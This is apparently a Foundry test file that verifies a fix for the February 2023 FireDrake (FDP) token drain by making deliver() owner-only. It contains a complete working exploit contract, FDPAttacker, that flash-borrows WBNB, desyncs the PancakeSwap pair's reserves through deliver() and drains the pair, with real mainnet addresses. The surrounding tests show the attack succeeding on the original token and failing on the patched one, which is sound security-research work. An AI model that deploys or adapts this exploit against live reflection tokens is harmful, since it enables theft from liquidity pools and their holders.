// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the FDP (FireDrake, Feb 2023) deliver() reserve-desync drain.
//
// The fix (patch/fix.diff): FIREDRAKE.deliver() gets the `onlyOwner()` modifier the token
// already uses for excludeAccount(), includeAccount(), setTaxFeePercent() and its other
// setters. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/FIREDRAKE.sol) compiled with the on-chain contract's exact compiler settings
// (v0.6.12, optimizer off); it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-02-FDP_exp -vv

interface IFdp {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function deliver(uint256) external;
    function owner() external view returns (address);
    function isExcluded(address) external view returns (bool);
    function totalFees() external view returns (uint256);
}

interface IWbnb {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPair {
    function swap(uint256, uint256, address, bytes calldata) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata,
        address,
        uint256
    ) external;
    function swapExactETHForTokensSupportingFeeOnTransferTokens(uint256, address[] calldata, address, uint256)
        external
        payable;
}

interface IDPP {
    function flashLoan(uint256, uint256, address, bytes calldata) external;
}

IWbnb constant WBNB = IWbnb(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IFdp constant FDP = IFdp(0x1954b6bd198c29c3ecF2D6F6bc70A4D41eA1CC07);
IPair constant FDP_WBNB = IPair(0x6db8209C3583E7Cecb01d3025c472D1eDDBE49F3);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IDPP constant DPP = IDPP(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);

/// The DeFiHackLabs attack from test/FDP_exp.sol (testHack + DPPFlashLoanCall), moved into
/// its own contract so it can run against both versions.
contract FDPAttacker {
    function run() external {
        DPP.flashLoan(16.32 ether, 0, address(this), "0x1");
        WBNB.transfer(msg.sender, WBNB.balanceOf(address(this)));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        FDP.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(FDP);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            16.32 ether, 0, path, address(this), type(uint256).max
        );

        FDP.deliver(28_463.16 ether);

        FDP_WBNB.swap(0, WBNB.balanceOf(address(FDP_WBNB)) - 0.15 ether, address(this), "");

        WBNB.transfer(address(DPP), baseAmount);
    }
}

contract FDPPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1954b6bd198c29c3ecf2d6f6bc70a4d41ea1cc07.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 25_430_418);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(FDP), "FDP");
        vm.label(address(FDP_WBNB), "PancakePair: FDP-WBNB");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(address(DPP), "DODO DPP");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(FDP), code);
    }

    function _pairROwned() internal view returns (uint256) {
        return uint256(vm.load(address(FDP), keccak256(abi.encode(address(FDP_WBNB), uint256(1)))));
    }

    function _buyFdp(address who, uint256 bnb) internal returns (uint256 bought) {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(FDP);
        vm.deal(who, bnb);
        uint256 before = FDP.balanceOf(who);
        vm.prank(who);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: bnb}(0, path, who, block.timestamp);
        bought = FDP.balanceOf(who) - before;
    }

    /// Control: on the original token the attack drains the pair's WBNB down to 0.15.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(FDP_WBNB));
        FDPAttacker attacker = new FDPAttacker();
        attacker.run();

        uint256 profit = WBNB.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(FDP_WBNB)), 18);
        assertEq(profit, 16_176_701_609_462_839_506, "vulnerable FDP pair should be drained of ~16.18 WBNB");
        assertEq(WBNB.balanceOf(address(FDP_WBNB)), 0.15 ether, "pair left with 0.15 WBNB");
    }

    /// The patched token: the same attack reverts at deliver() and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(FDP_WBNB));
        // FDP.balanceOf(pair) reverts at this block ("Amount must be less than total
        // reflections": the pair's _rOwned exceeds _rTotal until the attacker's buy), so the
        // pair's raw reflection balance _rOwned[pair] (mapping in slot 1) is read instead.
        uint256 pairROwnedBefore = _pairROwned();
        (uint112 r0Before, uint112 r1Before,) = FDP_WBNB.getReserves();
        uint256 feesBefore = FDP.totalFees();

        FDPAttacker attacker = new FDPAttacker();
        vm.expectRevert("Ownable: caller is not the owner");
        attacker.run();

        (uint112 r0After, uint112 r1After,) = FDP_WBNB.getReserves();
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(FDP_WBNB)), 18);
        emit log_named_uint("patched: pair _rOwned after", _pairROwned());
        assertEq(WBNB.balanceOf(address(FDP_WBNB)), pairWbnbBefore, "pair keeps its WBNB");
        assertGt(pairROwnedBefore, 0, "slot 1 is _rOwned");
        assertGt(pairROwnedBefore, uint256(vm.load(address(FDP), bytes32(uint256(7)))), "_rOwned[pair] > _rTotal (slot 7)");
        assertEq(_pairROwned(), pairROwnedBefore, "pair FDP reflection balance unchanged");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
        assertEq(FDP.totalFees(), feesBefore, "no reflections delivered");
        assertEq(WBNB.balanceOf(address(this)), 0, "attacker gains nothing");
    }

    /// deliver() is closed to everyone but the owner. The offline state snapshot does not
    /// record FDP's owner slot, so owner() reads address(0) here; the test gives the token an
    /// owner (Ownable._owner is the only variable in slot 0) and shows the gate both ways.
    function test_patched_deliverOnlyForOwner() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address admin = makeAddr("admin");

        uint256 aliceBal = _buyFdp(alice, 1 ether);
        assertGt(aliceBal, 0, "alice bought FDP");
        vm.startPrank(alice);
        vm.expectRevert("Ownable: caller is not the owner");
        FDP.deliver(aliceBal / 2);
        FDP.transfer(admin, aliceBal / 2);
        vm.stopPrank();

        vm.store(address(FDP), bytes32(uint256(0)), bytes32(uint256(uint160(admin))));
        assertEq(FDP.owner(), admin, "slot 0 is _owner");
        assertFalse(FDP.isExcluded(admin), "admin is a reflection holder");
        uint256 adminBal = FDP.balanceOf(admin);
        uint256 feesBefore = FDP.totalFees();
        uint256 aliceBefore = FDP.balanceOf(alice);
        vm.prank(admin);
        FDP.deliver(adminBal / 2);
        assertEq(FDP.totalFees(), feesBefore + adminBal / 2, "owner's delivery recorded");
        assertGt(FDP.balanceOf(alice), aliceBefore, "holders receive the reflection");
    }

    /// Ordinary buys, transfers and sells are unaffected by the patch.
    function test_patched_buyTransferSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 aliceBal = _buyFdp(alice, 1 ether);
        assertGt(aliceBal, 0, "alice bought FDP");

        vm.prank(alice);
        FDP.transfer(bob, aliceBal / 2);
        assertEq(FDP.balanceOf(bob), aliceBal / 2, "bob received FDP (no transfer fee at the fork block)");

        address[] memory path = new address[](2);
        path[0] = address(FDP);
        path[1] = address(WBNB);
        vm.startPrank(bob);
        FDP.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(aliceBal / 2, 0, path, bob, block.timestamp);
        vm.stopPrank();
        assertEq(FDP.balanceOf(bob), 0, "bob sold all his FDP");
        assertGt(WBNB.balanceOf(bob), 0.4 ether, "bob got WBNB back");
    }
}
